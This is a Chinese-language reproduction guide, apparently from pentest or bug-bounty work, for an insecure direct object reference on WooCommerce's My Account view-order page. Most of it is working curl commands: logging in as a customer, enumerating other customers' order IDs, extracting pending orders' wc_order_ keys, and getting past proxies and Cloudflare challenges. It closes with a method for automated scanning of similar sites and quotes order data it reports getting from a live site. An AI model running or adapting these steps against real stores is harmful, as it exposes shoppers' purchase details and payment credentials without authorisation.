# WooCommerce My Account 订单详情页 IDOR：/my-account/view-order/{order_id}/ 缺失归属校验

## 一句话
WordPress + WooCommerce 站点上，只要 My Account 的订单详情页路由被主题或页面构建器接管渲染，
`/my-account/view-order/{order_id}/` 可能**不做 `current_user_can('view_order', $order_id)` 校验**：
任意已登录的低权 customer（自建即可，无需 admin / nonce / order_key）传入他人自增 order_id，
即 200 渲染对方订单的商品名、数量、Gift Card Amount（面额）、成交金额与支付方式；
对仍为 **pending** 的订单还会回显 order_key（`wc_order_*`），而 order_key 是订单支付页与订单接口的凭据之一。
全站订单可按自增 ID 批量枚举。

## 前置条件
- 目标跑 WordPress + WooCommerce，`/my-account/view-order/{order_id}/` 路由存在可达
- 一个普通 customer 账号即可（站点开放注册；用真实邮箱域即可注册，无需任何特权）
- 无需 admin、无需 CSRF nonce、无需已知 order_key、无需受害者的任何信息
- 执行机直连源站：`curl -4 -sk --noproxy '*'`（经代理常被边缘层改写，造成假阴性）；cookie 用 `-c/-b` 配对
- **判据必须以正文订单块有无为准**——有内容 200、无内容 200、匿名 200，状态码完全不可区分

## 复现步骤

### 0) 取得低权 customer 会话
示例走 ShopEngine 的免 nonce 登录端点（本站实测可用；其他站点用 `/wp-login.php` 或 `/my-account/` 登录表单亦可，只要能拿到 `wordpress_logged_in_*`）：
```bash
T=https://<target>
curl -sk -4 --noproxy '*' -c cust.cj -X POST \
  -H 'Content-Type: application/json' \
  --data '{"user_login":"<自有账号>","user_password":"<REDACTED>"}' \
  "$T/wp-json/shopengine-builder/v1/widgets_partials/checkout_login"
# 期望: 200 body `true`  +  Set-Cookie: wordpress_logged_in_<hash>=...
```

### 1) 前置断言：该账号名下没有任何订单
```bash
curl -sk -4 --noproxy '*' -b cust.cj "$T/my-account/orders/"
# 期望正文含: "No order has been made yet."
```
⇒ 后面读到的任何订单都不属于本会话，归属结论无需依赖"猜测该 id 是别人的"。

### 2) 主判据：读他人订单详情
```bash
curl -sk -4 --noproxy '*' -b cust.cj "$T/my-account/view-order/<他人order_id>/" | tee vo.html
grep -c 'order_details' vo.html        # >0 即命中订单块
```
命中时正文形态（实测样本）：
```
Product | Uniqlo - 100 USD ×1 | Gift Card Amount: 100 USD | $79.13
Subtotal $79.13 | Payment method: Pay via crypto. | Total $79.13
```
交叉印证该 id 确为真实他人订单：同一订单号在支付插件侧（如 cryptomus-pay/check-status）应回同一金额与 paid 状态。

### 3) 阴性/阳性对照（必做，三步缺一即易误判）
| 请求 | 期望 | 排除什么 |
|---|---|---|
| `GET /my-account/view-order/999999/`（不存在 id） | 200 但 `order_details` 计数 = 0 | 排除"页面模板里固定写着订单块" |
| `GET /my-account/view-order/<真实他人id>/` **不带 cookie** | 200 但无订单块、呈现登录表单 | 排除"订单数据是静态渲染/预置内容" |
| 连续多个真实 id（如 19801 / 19805 / 20000 / 20100） | 均 200，且商品名/金额**各不相同** | 排除缓存、CDN 固定页 |
| 匿名访问一个不存在 id | 200 无块 | 补齐基线 |

### 4) 更严重：pending 订单连带泄露 order_key
```bash
curl -sk -4 --noproxy '*' -b cust.cj "$T/my-account/view-order/<pending_id>/" \
  | grep -oE 'key=wc_order_[A-Za-z0-9]+'
# 正文含: /order-review/pay/<id>/?pay_for_order=true&key=wc_order_XXXXXXXXXXXXX
```
order_key 是订单支付页与订单接口的凭据之一，配合 `billing_email` 可进一步读取订单/推进支付流程。

### 5) 定位缺失点：证明不是"全局读订单"的误报
```bash
curl -sk -4 --noproxy '*' -b cust.cj "$T/wp-json/wc/store/v1/order/<id>"
# 403 {"code":"woocommerce_rest_invalid_user","message":"This order belongs to a different customer."}
curl -sk -4 --noproxy '*' -b cust.cj "$T/wp-json/wc/v3/orders/<id>"
# 401 {"code":"woocommerce_rest_cannot_view",...}
```
REST 侧访问控制正常、仅页面路由能越权读 ⇒ 缺口精确定位在 My Account 的 view-order 渲染层
（典型成因：主题/页面构建器重写了 my-account 模板，未调用 `current_user_can('view_order', $order_id)`）。
这一组对照同时把"站点整体读订单接口裸奔"的误报可能排除掉。

## 判定速查
- 成立：自有订单列表为空 + 他人 id 的 view-order 正文出现订单块（商品/面额/金额/支付方式）
- 成立加强：pending 单回显 `wc_order_*`；连续 id 内容互异
- 不成立：只出登录表单；或任意 id（含不存在 id）都渲染同样的订单块（模板写死）；或需 order_key/billing_email 才能读（那属于正常的前台访客订单凭证机制）

## 影响边界（别越界主张）
- 可得：商品品牌、数量、面额、成交价、支付方式、下单时间；pending 单的 order_key
- **不可得**：卡号/兑换码/序列号等交付内容——这些通常不在订单详情页渲染（实测全页检索 card code / voucher / serial 均无命中）
- 价值：全站交易规模测绘、订单元数据批量导出、pending 单 order_key 为后续订单/支付面提供凭据支点

## 失败时的常见原因
- 全部只返回登录表单 → 该站 view-order 校验正常（原生 WooCommerce 行为），本条不成立
- 200 但无订单块 → id 不存在或已删除；先确认步骤 1 的自有订单前提，并换一个确认存在的近期 id
- 302 跳 `/my-account/` → 未登录/cookie 未生效（检查 Set-Cookie 的 domain/path、`-c` 与 `-b` 是否配对、是否走了代理改写了响应）
- 全部 404 → 该站 My Account 页面 slug 被构建器改过，先在首页/导航里找实际 "My account" 链接
- "看起来有内容"却计数为 0 → 目测误判；必须用结构化块（CSS 类/`order_details` 容器）计数判定
- 全文含 `Just a moment...` → 撞上 Cloudflare 挑战页，换直连或调整 UA/出口，别把挑战页当负样本

## 泛化：同类站点的自动化扫法
1. 自建 customer → `view-order/{id}` 抽样（从 1 与近期 id 两端各抽几个）
2. 机器判据：grep `order_details` / `order-review` 块计数 > 0
3. 命中立刻做两组阴性对照：不存在 id（999999）+ 匿名无 cookie
4. 用 `/wp-json/wc/store/v1/order/{id}` 的 403 different customer 作为"同 id 本应被拒"的参照
5. 只读验证；pending 单只记录 order_key 存在性，不推进支付、不改单状态